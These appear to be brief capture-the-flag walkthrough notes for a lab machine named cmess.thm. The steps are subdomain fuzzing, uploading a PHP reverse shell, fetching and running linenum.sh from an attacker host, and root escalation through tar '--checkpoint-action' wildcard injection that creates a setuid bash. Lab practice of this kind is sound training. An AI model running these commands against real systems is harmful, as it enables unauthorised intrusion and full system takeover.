1. wfuzz -c -f  sub-fighter -x top500.txt -u 'http://cmess.thm' -H "HOST: FUZZ.cmess.htm" --hw 290 
2. Upload php reverse shell file in uploads

1. python -m SimpleHTTPServer 80
2. wget http://ip/linenum.sh
3. chmod +x linenum.sh
4. ./linenum.sh
5. You will see a password file, cat it take password and open ssh shell
6. echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/andre/backup/shell.sh
7. chmod +x shell.sh
8. touch /home/andre/backup/--checkpoint=1 
9. touch /home/andre/backup/--checkpoint-action=exec=sh\ shell.sh
